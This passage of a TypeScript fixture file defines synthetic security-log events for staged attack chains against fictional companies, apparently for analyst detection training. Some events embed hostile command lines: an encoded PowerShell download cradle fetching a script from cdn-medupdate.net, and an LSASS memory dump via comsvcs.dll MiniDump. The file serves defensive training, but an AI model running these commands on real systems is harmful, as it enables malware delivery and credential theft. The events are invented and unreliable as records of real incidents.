    description: "SRV-NXC-RDS01 refused a network logon (type 3, NTLM) for j.chen from 185.220.101.45, workstation WIN-3VQ8KD2RLMP: Status 0xC0000234, the account is locked out",
    mitre_technique: "T1110.003", mitre_tactic: "Credential Access",
    raw: { "event.code": "4625", "winlog.channel": "Security", "winlog.computer_name": "SRV-NXC-RDS01.nexacorp.com",
           "winlog.provider_name": "Microsoft-Windows-Security-Auditing",
           "winlog.event_data.TargetUserName": "j.chen", "winlog.event_data.TargetDomainName": "NEXACORP",
           "winlog.event_data.Status": "0xC0000234", "winlog.event_data.SubStatus": "0x0", "winlog.event_data.FailureReason": "%%2307",
           "winlog.event_data.LogonType": "3", "winlog.event_data.LogonProcessName": "NtLmSsp ",
           "winlog.event_data.AuthenticationPackageName": "NTLM", "winlog.event_data.WorkstationName": "WIN-3VQ8KD2RLMP",
           "winlog.event_data.IpAddress": "185.220.101.45", "winlog.event_data.IpPort": "0",
           "source.ip": "185.220.101.45", "source.geo.country_name": "Netherlands",
           "host.name": "SRV-NXC-RDS01.nexacorp.com", "action_result": "deny" }
  },
  {
    id: "nx_d5", ts: "2026-05-10T17:08:12.000Z", source: "ad", event_type: "auth_success",
    severity: "high", vendor: "Windows Security",
    hostname: "SRV-NXC-RDS01", src_ip: "185.220.101.45",
    description: "Remote Desktop logon (type 10) to SRV-NXC-RDS01 as m.torres from 185.220.101.45, workstation WIN-3VQ8KD2RLMP: the password the spray guessed for m.torres opened a desktop session on the published server",
    mitre_technique: "T1078.002", mitre_tactic: "Initial Access",
    raw: { "event.code": "4624", "winlog.channel": "Security", "winlog.computer_name": "SRV-NXC-RDS01.nexacorp.com",
           "winlog.provider_name": "Microsoft-Windows-Security-Auditing",
           "winlog.event_data.TargetUserName": "m.torres", "winlog.event_data.TargetDomainName": "NEXACORP",
           "winlog.event_data.LogonType": "10", "winlog.event_data.LogonProcessName": "User32 ",
           "winlog.event_data.AuthenticationPackageName": "Negotiate", "winlog.event_data.WorkstationName": "WIN-3VQ8KD2RLMP",
           "winlog.event_data.IpAddress": "185.220.101.45", "winlog.event_data.IpPort": "0",
           "source.ip": "185.220.101.45", "source.geo.country_name": "Netherlands",
           "host.name": "SRV-NXC-RDS01.nexacorp.com", "action_result": "allowed" }
  },
];

// ── MedCore Regional Hospital (SentinelOne + Azure AD + Check Point) ──────────
// Chain A: Ransomware - phishing docm → macro → C2 → EMR encryption
// Chain B: Insider nurse - bulk patient records download → USB exfil
// Chain C: VPN brute force → WS-NURS lateral movement → PACS access
const MEDCORE_ATTACKS: TelemetryEvent[] = [
  // ── Chain A ──────────────────────────────────────────────────────────────
  {
    id: "mc_a1", ts: "2026-05-10T08:08:00.000Z", source: "o365", event_type: "email_received",
    severity: "medium", vendor: "Microsoft 365 Unified Audit Log", user_email: "dr.peters@medcorehealth.org",
    network: { domain: "rijksoverheid-zorg.nl" },
    description: "Email with attachment Melding_2026_05.docm delivered from meldpunt@rijksoverheid-zorg.nl to dr.peters - DKIM and DMARC failed",
    mitre_technique: "T1566.001",
    raw: {
      "data.office365.Operation": "MessageDelivered",
      "data.office365.ResultStatus": "Delivered",
      "data.office365.AttachmentNames": "Melding_2026_05.docm",
      "data.office365.SenderDomain": "rijksoverheid-zorg.nl",
      "email.from.address": "meldpunt@rijksoverheid-zorg.nl",
      "email.to.address": "dr.peters@medcorehealth.org",
      "email.subject": "Melding zorgstelsel - actie vereist (mei 2026)",
      "email.spf": "pass",
      "email.dkim": "fail",
      "email.dmarc": "fail",
      "action_result": "allowed" }
  },
  {
    id: "mc_a2", ts: "2026-05-10T08:14:00.000Z", source: "edr", event_type: "process_create",
    severity: "medium", vendor: "SentinelOne", hostname: "WS-MED-PETERS", user_email: "dr.peters@medcorehealth.org", src_ip: "192.168.10.78",
    description: "Opening a Word document on WS-MED-PETERS triggered a hidden command line and then a hidden PowerShell command",
    mitre_technique: "T1059.001",
    process: { name: "powershell.exe", pid: 4422, parent_name: "cmd.exe", parent_pid: 4421, user: "dr.peters", integrity: "high", cmdline: "powershell.exe -WindowStyle Hidden -EncodedCommand JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAOwAkAGMALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AYwBkAG4ALQBtAGUAZAB1AHAAZABhAHQAZQAuAG4AZQB0AC8AbQAuAHAAcwAxACcAKQA=", hash: { sha256: "f10052e10c319749ccd6aead272df3e831e4d4224a32ac589e1a577db38e2b70" } },
    file: { path: "C:\\Users\\dr.peters\\AppData\\Local\\Temp\\Melding_2026_05.docm", sha256: "f10052e10c319749ccd6aead272df3e831e4d4224a32ac589e1a577db38e2b70" },
    raw: { "s1.indicator.name": "OFFICE_MACRO_CMD_SPAWN", "action_result": "allowed" }
  },
  {
    // DNS is SIEM-normalized (ECS dns.* schema), so it is attributed to the DNS feed,
    // not to a firewall - a NGFW is not the DNS sensor of record here (audit V-02).
    id: "mc_a3", ts: "2026-05-10T08:16:00.000Z", source: "dns", event_type: "dns_query",
    severity: "high", hostname: "WS-MED-PETERS", src_ip: "192.168.10.78",
    network: { domain: "cdn-medupdate.net" },
    description: "WS-MED-PETERS queried cdn-medupdate.net and received 198.51.100.214",
    mitre_technique: "T1071.001",
    raw: { "dns.question.name": "cdn-medupdate.net", "dns.question.type": "A", "dns.response_code": "NOERROR", "dns.answers.data": "198.51.100.214", "dns.answers.ttl": "300", "action_result": "allowed" }
  },
  {
    // The dump lands on disk first: comsvcs.dll MiniDump writes the file, and S1's storyline flags the
    // LSASS read once the write completes (mc_a3b names this file).
    id: "mc_a3a", ts: "2026-05-10T08:26:57.000Z", source: "edr", event_type: "file_create",
    severity: "medium", vendor: "SentinelOne", hostname: "WS-MED-PETERS", user_email: "dr.peters@medcorehealth.org", src_ip: "192.168.10.78",
    description: "rundll32.exe on WS-MED-PETERS created C:\\Users\\Public\\wer8812.dmp",
    mitre_technique: "T1003.001",
    process: { name: "rundll32.exe", pid: 4517, parent_name: "powershell.exe", parent_pid: 4422, user: "dr.peters", integrity: "high",
               path: "C:\\Windows\\System32\\rundll32.exe", cmdline: "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Users\\Public\\wer8812.dmp full" },
    file: { path: "C:\\Users\\Public\\wer8812.dmp", name: "wer8812.dmp" },
    raw: { "s1.eventType": "File Creation", "action_result": "allowed" }
  },
  {
    // The way to the EMR server: k.devries (IT) had signed in to this desktop for a support call, so the
    // payload dumps LSASS for the cached admin credential. Dumping LSASS needs an elevated token: clinical
    // desktops give the signed-in clinician local admin with UAC off for the legacy EMR client, so the
    // macro's PowerShell already runs High (mc_a2). S1's policy is Protect for malicious and Detect for
    // suspicious threats, so this one is flagged and not stopped, while the ransomware (mc_a4) is killed.
    id: "mc_a3b", ts: "2026-05-10T08:27:00.000Z", source: "edr", event_type: "process_access",
    severity: "high", vendor: "SentinelOne", hostname: "WS-MED-PETERS", user_email: "dr.peters@medcorehealth.org", src_ip: "192.168.10.78",
    is_detection: true,
    description: "rundll32.exe started by the hidden PowerShell on WS-MED-PETERS wrote a memory dump of lsass.exe with comsvcs.dll MiniDump",
    mitre_technique: "T1003.001",
    process: { name: "rundll32.exe", pid: 4517, parent_name: "powershell.exe", parent_pid: 4422, user: "dr.peters", integrity: "high",
               path: "C:\\Windows\\System32\\rundll32.exe", cmdline: "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Users\\Public\\wer8812.dmp full" },
    file: { path: "C:\\Users\\Public\\wer8812.dmp", name: "wer8812.dmp" },
    raw: { "s1.eventType": "Indicators", "s1.indicator.name": "LSASS_MEMORY_READ", "s1.tgtProcName": "lsass.exe", "s1.granted_access": "0x1FFFFF", "s1.mitigation_status": "not_mitigated", "s1.threat.mitigationStatus": "not_mitigated", "s1.threat.confidenceLevel": "suspicious", "s1.detection.classification": "Suspicious Activity", "action_result": "allowed" }
  },
  {
    // The stolen credential is used from the phished desktop: PsExec's network logon with NTLM to the EMR
    // server, seconds before it installs its service there (mc_a3d).
    id: "mc_a3c", ts: "2026-05-10T08:46:57.000Z", source: "ad", event_type: "auth_success",
    severity: "medium", vendor: "Windows Security", user_email: "k.devries@medcorehealth.org", src_ip: "192.168.10.78",
    hostname: "SRV-MEDCORE-EMR01",
    description: "k.devries signed in over the network to SRV-MEDCORE-EMR01 from WS-MED-PETERS (192.168.10.78) with NTLM",
    mitre_technique: "T1550.002",
    raw: { "winlog.event_id": "4624", "winlog.event_data.LogonType": "3", "winlog.event_data.AuthenticationPackageName": "NTLM", "winlog.event_data.LmPackageName": "NTLM V2", "winlog.event_data.LogonProcessName": "NtLmSsp ", "winlog.event_data.TargetUserName": "k.devries", "winlog.event_data.TargetDomainName": "MEDCORE", "winlog.event_data.TargetLogonId": "0x7A21F3", "winlog.event_data.WorkstationName": "WS-MED-PETERS", "winlog.event_data.IpAddress": "192.168.10.78", "winlog.event_data.IpPort": "51644", "action_result": "allowed" }
  },
  {
    // PsExec installs its service on the target before it runs anything there.
    // The System log's 7045 names the service, not the account: the installer is the SID in the record's
    // Security element, and k.devries is found through the network logon two seconds earlier (mc_a3c).
    id: "mc_a3d", ts: "2026-05-10T08:47:00.000Z", source: "ad", event_type: "service_install",
    severity: "high", vendor: "Windows Security", src_ip: "192.168.10.200",
    hostname: "SRV-MEDCORE-EMR01",
    description: "The PSEXESVC service was installed on SRV-MEDCORE-EMR01 under the network session k.devries opened from WS-MED-PETERS",
    mitre_technique: "T1569.002",
    raw: { "winlog.channel": "System", "winlog.provider_name": "Service Control Manager", "winlog.event_id": "7045", "winlog.event_data.ServiceName": "PSEXESVC", "winlog.event_data.ImagePath": "%SystemRoot%\\PSEXESVC.exe", "winlog.event_data.ServiceType": "user mode service", "winlog.event_data.StartType": "demand start", "winlog.event_data.AccountName": "LocalSystem", "action_result": "allowed" }
  },
  {
    id: "mc_a4", ts: "2026-05-10T08:49:00.000Z", source: "edr", event_type: "av_detection",
    severity: "critical", vendor: "SentinelOne", hostname: "SRV-MEDCORE-EMR01", src_ip: "192.168.10.200",
    description: "Ransomware.MedLock detected on SRV-MEDCORE-EMR01",
    mitre_technique: "T1486",
    process: { name: "taskhost.exe", pid: 4460, parent_name: "psexesvc.exe", parent_pid: 4459, user: "SYSTEM",
               path: "C:\\Windows\\Temp\\taskhost.exe", cmdline: "C:\\Windows\\Temp\\taskhost.exe",
               hash: { sha256: "f2da3d1410c5058720a4307acf5fec7fc2b54285be9dd89eae108cce368dcde7" } },
    file: { path: "C:\\Windows\\Temp\\taskhost.exe", sha256: "f2da3d1410c5058720a4307acf5fec7fc2b54285be9dd89eae108cce368dcde7" },
    raw: { "s1.eventType": "Threats", "s1.threat.threatName": "Ransomware.MedLock", "s1.threat.confidenceLevel": "malicious", "s1.threat.classification": "Ransomware", "s1.threat.mitigationStatus": "mitigated", "threat.name": "Ransomware.MedLock", "action_result": "process_killed", "s1.files_encrypted": "847", "s1.network_isolated": "true", "s1.rollback_available": "true", "file.hash.sha256": "f2da3d1410c5058720a4307acf5fec7fc2b54285be9dd89eae108cce368dcde7" }
  },
  // ── Chain B ──────────────────────────────────────────────────────────────
  {
    id: "mc_b1", ts: "2026-05-10T11:02:00.000Z", source: "o365", event_type: "sharepoint_access",
    severity: "medium", vendor: "Microsoft 365 Unified Audit Log", user_email: "n.smits@medcorehealth.org", src_ip: "192.168.10.45",
    description: "n.smits downloaded 94 patient PDFs from SharePoint /sites/clinical",
    mitre_technique: "T1213",
    raw: { "data.office365.Operation": "FileDownloaded", "data.office365.SiteUrl": "/sites/clinical/PatientRecords", "data.office365.ItemsDownloaded": "94", "action_result": "allowed" }
  },
  {
    id: "mc_b2", ts: "2026-05-10T11:18:00.000Z", source: "edr", event_type: "file_create",
    severity: "medium", vendor: "SentinelOne", hostname: "WS-MED-045", user_email: "n.smits@medcorehealth.org", src_ip: "192.168.10.45",
    description: "n.smits copied 94 patient PDF files to USB F:\\ on WS-MED-045",
    mitre_technique: "T1052.001",
    // The copy is Explorer writing to the removable drive: S1 records the writing process.
    process: { name: "explorer.exe", pid: 5124, path: "C:\\Windows\\explorer.exe", cmdline: "C:\\Windows\\Explorer.EXE", user: "n.smits", parent_name: "userinit.exe" },
    file: { path: "F:\\PatientRecords\\Clinical_0094.pdf", name: "Clinical_0094.pdf" },
    raw: { "s1.eventType": "File Creation", "action_result": "allowed" }
  },
  {
    id: "mc_b3", ts: "2026-05-10T11:30:00.000Z", source: "cloud_azure", event_type: "cloud_api_call",
    severity: "high", vendor: "Microsoft Entra ID", user_email: "n.smits@medcorehealth.org", src_ip: "192.168.10.45",
    description: "n.smits's account queried the full Azure AD directory, returning all 3,800 staff records in a single call",
    mitre_technique: "T1087.002",
    raw: { "azure.activitylogs.operationName": "Microsoft.Graph/users/read", "azure.resource.id": "/v1.0/users", "azure.activitylogs.resultType": "Succeeded", "action_result": "allowed" }
  },
  {
    id: "mc_b4", ts: "2026-05-10T11:42:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "critical", vendor: "Check Point NGFW", src_ip: "192.168.10.45", dst_ip: "198.51.100.215", dst_port: 443,
    description: "1.8 GB outbound HTTPS transfer from WS-MED-045 to 198.51.100.215 (FI) with no matching TLS SNI",
    mitre_technique: "T1041",
    raw: { "action": "Accept", "appi_name": "HTTPS", "client_outbound_bytes": "1932735283", "src": "192.168.10.45", "dst": "198.51.100.215", "svc": "443", "proto": "6", "protocol": "TCP", "rule_name": "Internal-to-Any-Outbound", "layer_name": "Network", "destination.geo.country_name": "Finland", "action_result": "allowed" }
  },
  chainAlert({ id: "mc_b5", ts: "2026-05-10T11:43:00.000Z", name: "Large outbound transfer to a destination with no prior history", product: "Azure Sentinel", severity: "High", mitre: "T1048", user: "n.smits@medcorehealth.org", host: "WS-MED-045", ip: "198.51.100.215", props: {"Bytes Sent": "1932735283", "Destination IP": "198.51.100.215", "TLS SNI": "none", "Prior Connections (30d)": "0"}, description: "Sentinel raised a High alert for WS-MED-045: 1.8 GB sent to 198.51.100.215, a destination with no connections in the last 30 days and no TLS SNI." }),
  // ── Chain C ──────────────────────────────────────────────────────────────
  {
    id: "mc_c1", ts: "2026-05-10T13:10:00.000Z", source: "vpn", event_type: "auth_failure",
    severity: "medium", vendor: "Cisco AnyConnect", user_email: "p.hoekstra@medcorehealth.org", src_ip: "198.51.100.216",
    description: "12 failed VPN authentications for p.hoekstra from 198.51.100.216 (Kyiv, UA) in five minutes",
    mitre_technique: "T1110.001",
    raw: { "cisco.asa.message_id": "113005", "event.outcome": "failure", "cisco.asa.reason": "AAA failure", "cisco.asa.username": "p.hoekstra", "cisco.asa.tunnel_group": "Physicians-Full", "source.ip": "198.51.100.216", "source.geo.country_iso_code": "UA", "source.geo.city_name": "Kyiv", "action_result": "blocked" }
  },
  {
    id: "mc_c2", ts: "2026-05-10T13:16:00.000Z", source: "vpn", event_type: "vpn_login",
    severity: "medium", vendor: "Cisco AnyConnect", user_email: "p.hoekstra@medcorehealth.org", src_ip: "198.51.100.216",
    description: "p.hoekstra connected to the VPN from 198.51.100.216 (Kyiv, UA) - the same IP as the earlier failures",
    mitre_technique: "T1078",
    raw: { "cisco.asa.message_id": "113039", "cisco.asa.session_type": "AnyConnect-Parent", "cisco.asa.tunnel_group": "Physicians-Full", "cisco.asa.username": "p.hoekstra", "source.ip": "198.51.100.216", "source.geo.country_iso_code": "UA", "action_result": "allowed" }
  },
  chainAlert({ id: "mc_c2b", ts: "2026-05-10T13:16:40.000Z", name: "VPN sign-in after repeated failures from a foreign IP", product: "Azure Sentinel", severity: "Medium", mitre: "T1110.001", user: "p.hoekstra@medcorehealth.org", ip: "198.51.100.216", props: {"Failed Attempts": "12", "Source Country": "UA", "Successful Account": "p.hoekstra"}, description: "Sentinel raised a Medium alert for p.hoekstra: 12 failed AnyConnect authentications from 198.51.100.216 (UA), then a connected session from the same address." }),
  {
    id: "mc_c3", ts: "2026-05-10T13:24:00.000Z", source: "ad", event_type: "auth_success",
    severity: "high", vendor: "Windows Security", user_email: "p.hoekstra@medcorehealth.org", src_ip: "192.168.10.67",
    hostname: "SRV-MEDCORE-DC01",
    description: "p.hoekstra authenticated to domain controller SRV-MEDCORE-DC01 and requested access to the PACS imaging server",
    mitre_technique: "T1078.002",
    raw: { "winlog.event_id": "4769", "winlog.event_data.TargetUserName": "p.hoekstra@MEDCORE.NL", "winlog.event_data.ServiceName": "svc-pacs", "winlog.event_data.TicketOptions": "0x40810000", "winlog.event_data.TicketEncryptionType": "0x17", "winlog.event_data.Status": "0x0", "winlog.event_data.IpAddress": "::ffff:192.168.10.67", "action_result": "allowed" }
  },
  {
    id: "mc_c4", ts: "2026-05-10T13:35:00.000Z", source: "edr", event_type: "process_create",
    severity: "critical", vendor: "SentinelOne", hostname: "SRV-MEDCORE-PACS01", src_ip: "192.168.10.150",
    description: "robocopy ran as p.hoekstra on SRV-MEDCORE-PACS01, copying the 2026 DICOM share (22 GB) to C:\\Temp\\backup",
    mitre_technique: "T1039",
    process: { name: "robocopy.exe", pid: 5512, parent_name: "cmd.exe", parent_pid: 5511, user: "p.hoekstra", cmdline: "robocopy \\\\SRV-MEDCORE-PACS01\\DICOM\\2026 C:\\Temp\\backup /E /Z" },
    raw: { "s1.indicator.name": "SUSPICIOUS_BULK_COPY", "action_result": "allowed" }
  },
  // ── Chain D - Cisco VPN brute force → clinical account compromise ──────────
  {
    id: "mc_d1", ts: "2026-05-10T18:00:00.000Z", source: "vpn", event_type: "vpn_failed",
    severity: "high", vendor: "Cisco AnyConnect", src_ip: "198.51.100.167",
    description: "55 VPN authentication failures from 198.51.100.167 against 9 clinician usernames",
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    raw: { "cisco.asa.message_id": "113005", "event.outcome": "failure",
           "cisco.asa.reason": "Authentication Failed", "cisco.asa.tunnel_group": "Clinical-VPN",
           "source.ip": "198.51.100.167", "source.geo.country_iso_code": "RU", "action_result": "deny" }
  },
  {
    id: "mc_d2", ts: "2026-05-10T18:03:00.000Z", source: "vpn", event_type: "auth_failure",
    severity: "high", vendor: "Cisco AnyConnect", src_ip: "198.51.100.167",
    description: "VPN failures from 198.51.100.167 reached 89; dr.dejong and l.bakker are now locked out",
    mitre_technique: "T1110.001", mitre_tactic: "Credential Access",
    raw: { "cisco.asa.message_id": "113005", "event.outcome": "failure",
           "cisco.asa.tunnel_group": "Clinical-VPN",
           "source.ip": "198.51.100.167", "source.geo.country_iso_code": "RU", "action_result": "deny" }
  },
  {
    id: "mc_d3", ts: "2026-05-10T18:05:00.000Z", source: "vpn", event_type: "vpn_login",
    severity: "critical", vendor: "Cisco AnyConnect", src_ip: "198.51.100.167",
    user_email: "l.willems@medcorehealth.org",
    description: "VPN authentication succeeded for l.willems from 198.51.100.167 (RU) on the Clinical-VPN tunnel group",
    mitre_technique: "T1078", mitre_tactic: "Initial Access",
    raw: { "cisco.asa.message_id": "113039", "cisco.asa.session_type": "AnyConnect-Parent",
           "event.outcome": "success",
           "cisco.asa.tunnel_group": "Clinical-VPN", "cisco.asa.username": "l.willems@medcorehealth.org",
           "cisco.asa.group_policy": "Clinical-Full",
           "source.ip": "198.51.100.167", "source.geo.country_iso_code": "RU",
           "source.geo.city_name": "Saint Petersburg",
           "action_result": "allowed" }
  },
  chainAlert({ id: "mc_d3b", ts: "2026-05-10T18:05:40.000Z", name: "Brute force followed by a successful VPN login", product: "Azure Sentinel", severity: "High", mitre: "T1110.003", user: "l.willems@medcorehealth.org", ip: "198.51.100.167", props: {"Failed Attempts": "19", "Targeted Usernames": "9", "Locked Accounts": "dr.dejong, l.bakker", "Successful Account": "l.willems"}, description: "Sentinel raised a High alert: 19 failed AnyConnect authentications against 9 usernames from 198.51.100.167, two lockouts, then a successful login for l.willems." }),
  {
    id: "mc_d4", ts: "2026-05-10T18:08:00.000Z", source: "edr", event_type: "net_connection",
    severity: "critical", vendor: "SentinelOne", hostname: "WS-NURS-022", src_ip: "198.51.100.167",
    user_email: "l.willems@medcorehealth.org",
    description: "An RDP connection to WS-NURS-022 originated from the VPN address assigned to l.willems's session",
    mitre_technique: "T1021.001", mitre_tactic: "Lateral Movement",
    raw: { "s1.eventType": "IP Connect",
           "s1.indicator.name": "REMOTE_DESKTOP_SESSION_FROM_VPN_RANGE",
           "source.ip": "198.51.100.167", "destination.port": "3389",
           "network.protocol": "tcp",
           "action_result": "allowed" }
  },
];

// ── RocketStack credential-stuffing → account takeover chain ──────────────────
// Extracted from the benign pool (was leaking as unordered random noise).
// Registered as a dedicated AttackStory in attackStories.ts (companies: ["rocketstack"]).
const ROCKETSTACK_CRED_STUFFING_ROWS: TelemetryEvent[] = [
  {
    id: "rs_bf_01", ts: "2026-05-10T11:30:00.000Z",
    source: "okta", event_type: "auth_failure", severity: "high",
    vendor: "Okta", src_ip: "198.51.100.217",
    mitre_technique: "T1110.004", mitre_tactic: "Credential Access",
    description: "63 Okta sign-in failures from 198.51.100.217 across 21 different usernames in four minutes",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "FAILURE",
           "okta.outcome.reason": "INVALID_CREDENTIALS",
           "okta.debugContext.debugData.riskLevel": "HIGH", "okta.client.geographicalContext.country": "China",
           "source.ip": "198.51.100.217", "action_result": "deny" }
  },
  {
    id: "rs_bf_02", ts: "2026-05-10T11:32:00.000Z",
    source: "okta", event_type: "auth_failure", severity: "high",
    vendor: "Okta", src_ip: "198.51.100.217",
    mitre_technique: "T1110.004", mitre_tactic: "Credential Access",
    description: "Okta ThreatInsight denied further requests from 198.51.100.217; three accounts were sent MFA challenges",
    raw: { "okta.eventType": "security.threat.detected",
           "okta.outcome.result": "DENY",
           "okta.outcome.reason": "BLOCKED_BY_THREATINSIGHT",
           "okta.debugContext.debugData.riskLevel": "HIGH", "source.ip": "198.51.100.217",
           "source.geo.country_name": "China", "action_result": "deny" }
  },
  {
    id: "rs_bf_03", ts: "2026-05-10T11:34:00.000Z",
    source: "okta", event_type: "account_lockout", severity: "high",
    vendor: "Okta", src_ip: "198.51.100.217",
    mitre_technique: "T1110.004", mitre_tactic: "Credential Access",
    description: "Okta locked the ops-admin account after repeated failed passwords from 198.51.100.217",
    raw: { "okta.eventType": "user.account.lock",
           "okta.target.alternateId": "ops-admin@rocketstack.io", "okta.target.type": "User",
           "okta.outcome.result": "SUCCESS", "okta.outcome.reason": "LOCKED_OUT",
           "okta.client.ipAddress": "198.51.100.217", "okta.client.geographicalContext.country": "China",
           "action_result": "deny" }
  },
  {
    id: "rs_bf_04", ts: "2026-05-10T11:36:00.000Z",
    source: "firewall", event_type: "ids_blocked", severity: "high",
    vendor: "FortiGate", src_ip: "198.51.100.217",
    mitre_technique: "T1110.004", mitre_tactic: "Credential Access",
    description: "FortiGate IPS dropped traffic from 198.51.100.217 matching signature Web.Login.Credential.Stuffing",
    raw: { "data.type": "utm", "data.subtype": "ips", "data.logid": "0419016384",
           "data.level": "alert", "data.action": "dropped", "data.severity": "high",
           "data.attack": "Web.Login.Credential.Stuffing",
           "data.attackid": "51234", "data.profile": "protect_client",
           "data.direction": "incoming", "data.srccountry": "China",
           "source.ip": "198.51.100.217", "action_result": "blocked" }
  },
  {
    id: "rs_bf_05_success", ts: "2026-05-10T11:31:00.000Z",
    source: "okta", event_type: "auth_success", severity: "high",
    vendor: "Okta", user_email: "a.kim@rocketstack.io", src_ip: "198.51.100.217",
    mitre_technique: "T1078", mitre_tactic: "Initial Access",
    description: "a.kim signed in successfully from 198.51.100.217 (Shenzhen, CN) using a python-requests client",
    raw: {
      "okta.eventType":             "user.session.start",
      "okta.outcome.result":         "SUCCESS",
      "okta.actor.alternateId":            "a.kim@rocketstack.io",
      "okta.actor.type":             "User",
      "okta.client.ipAddress":      "198.51.100.217",
      "okta.client.userAgent.rawUserAgent":      "python-requests/2.28.2",
      "okta.client.geographicalContext.country": "China",
      "okta.client.geographicalContext.city": "Shenzhen",
      "okta.authenticationContext.credentialType": "PASSWORD",
      "okta.securityContext.isProxy": "false",
      "okta.debugContext.debugData.riskLevel":             "HIGH",
      "okta.debugContext.debugData.riskReasons":           "IpHighRisk,ThreatIntelligenceNetwork",
      "okta.authenticationContext.externalSessionId":             "idx4xfg7haKimShenzhen8823",
      "okta.debugContext.debugData.behaviors": "New Device=POSITIVE, New Geo-Location=POSITIVE, New IP=POSITIVE",
      "event.action":                "logged-in",
      "event.outcome":               "success",
      "source.ip":                   "198.51.100.217"
    }
  },
  {
    // Attacker enrolls a new MFA device to persist beyond password reset
    id: "rs_bf_06_device_enroll", ts: "2026-05-10T11:33:00.000Z",
    source: "okta", event_type: "account_modify", severity: "critical",
    vendor: "Okta", user_email: "a.kim@rocketstack.io", src_ip: "198.51.100.217",
    mitre_technique: "T1098.005", mitre_tactic: "Persistence",
    description: "A new Okta Verify push factor was activated for a.kim from 198.51.100.217 (Shenzhen, CN)",
    raw: {
      "okta.eventType":                          "user.mfa.factor.activate",
      "okta.actor.alternateId":                         "a.kim@rocketstack.io",
      "okta.actor.type":                          "User",
      "okta.client.ipAddress":                   "198.51.100.217",
      "okta.client.userAgent.rawUserAgent":                   "python-requests/2.28.2",
      "okta.client.geographicalContext.country":   "China",
      "okta.client.geographicalContext.city":      "Shenzhen",
      "okta.debugContext.debugData.factor":     "OKTA_VERIFY_PUSH",
      "okta.target.alternateId":                 "a.kim@rocketstack.io",
      "okta.target.type":                         "User",
      "okta.outcome.result":                      "SUCCESS",
      "okta.debugContext.debugData.riskLevel":                          "HIGH",
      "okta.debugContext.debugData.riskReasons":                        "NewDevice,IpHighRisk,GeoVelocityAnomaly",
      "okta.authenticationContext.externalSessionId":                          "idx4xfg7haKimShenzhen8823",
      "okta.debugContext.debugData.behaviors":  "New Device=POSITIVE, New Geo-Location=POSITIVE",
      "event.action":                             "mfa-enroll",
      "event.outcome":                            "success",
      "source.ip":                                "198.51.100.217"
    }
  },
  {
    // Attacker uses a.kim's AWS credentials to enumerate IAM & S3
    id: "rs_bf_07_aws_enum", ts: "2026-05-10T11:35:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "critical",
    vendor: "AWS CloudTrail", user_email: "a.kim@rocketstack.io", src_ip: "198.51.100.217", geo: { country: "China", city: "Shenzhen" },
    mitre_technique: "T1087.004", mitre_tactic: "Discovery",
    description: "The a.kim IAM user called iam:ListRoles from 198.51.100.217 and received 42 roles",
    raw: {
      "aws.cloudtrail.eventSource":              "iam.amazonaws.com",
      "aws.cloudtrail.eventName":                "ListRoles",
      "aws.cloudtrail.awsRegion":                "us-east-1",
      "aws.cloudtrail.userIdentity.type":        "AssumedRole",
      "aws.cloudtrail.userIdentity.arn":         "arn:aws:sts::247316892041:assumed-role/rocketstack-okta-federated-admin/a.kim@rocketstack.io",
      "aws.cloudtrail.userIdentity.accessKeyId": "ASIAW4ZRX7OKKEXAMPLE",
      "aws.cloudtrail.sourceIPAddress":         "198.51.100.217",
      "aws.cloudtrail.userAgent":                "aws-cli/2.15.0 Python/3.11.0",
      "aws.cloudtrail.responseElements":         null,
      "aws.cloudtrail.requestParameters.pathPrefix": "/",
      "aws.cloudtrail.recipientAccountId":        "247316892041",
      "aws.cloudtrail.request_id":                "9795f3df-f727-4b59-9970-6a751bba2254",
      "cloud.account.id":                         "247316892041",
      "cloud.region":                             "us-east-1",
      "action_result":                            "allowed"
    }
  },
  {
    // Attacker clones private repos via a.kim's GitHub OAuth token
    id: "rs_bf_08_github_access", ts: "2026-05-10T11:38:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "critical",
    vendor: "GitHub Audit Log", user_email: "a.kim@rocketstack.io", src_ip: "198.51.100.217",
    mitre_technique: "T1213.003", mitre_tactic: "Collection",
    description: "The rocketstack-okta-sso OAuth token for a.kim cloned the private repo rocketstack/platform-core from 198.51.100.217",
    raw: {
      "github.action":                            "git.clone",
      "github.actor":                             "a.kim",
      "github.actor.ip":                          "198.51.100.217",
      "github.actor.user_agent":                  "git/2.41.0",
      "github.org":                               "rocketstack",
      "github.repo":                              "rocketstack/platform-core",
      "github.visibility":                        "private",
      "github.at":                                "2026-05-10T11:38:12.000Z",
      "github.transport_protocol":                "https",
      "github.transport_protocol_name":           "https",
      "github.geo.country_code":                  "CN",
      "github.geo.city":                          "Shenzhen",
      "github.oauth_application.name":            "rocketstack-okta-sso",
      "github.oauth_scopes":                      "repo,read:org,read:user",
      "github.programmatic_access_type":          "OAuth App token",
      "source.geo.country_name":                  "China",
      "source.geo.city_name":                     "Shenzhen",
      "action_result":                            "allowed"
    }
  },
];
// R4: shown in the order it happened (a.kim's success at 11:31 sits inside the spray).
export const ROCKETSTACK_CRED_STUFFING_CHAIN: TelemetryEvent[] = [...ROCKETSTACK_CRED_STUFFING_ROWS].sort((a, b) => Date.parse(a.ts) - Date.parse(b.ts));

// ── RocketStack Technologies (CrowdStrike + AWS + Okta + FortiGate) ───────────
// Chain A: Compromised Okta (TOR) → S3 customer database exfil
// Chain B: Malicious npm package → reverse shell on dev workstation
// Chain C: Container escape → crypto mining + lateral to prod secrets
const ROCKETSTACK_ATTACKS: TelemetryEvent[] = [
  // ── Chain A ──────────────────────────────────────────────────────────────
  {
    id: "rs_a1", ts: "2026-05-10T10:10:00.000Z", source: "okta", event_type: "auth_success",
    severity: "high", vendor: "Okta", user_email: "t.levy@rocketstack.io", src_ip: "198.51.100.218",
    description: "t.levy signed in from 198.51.100.218 four minutes after a sign-in from Tel Aviv; Okta flagged the IP as a proxy",
    mitre_technique: "T1078",
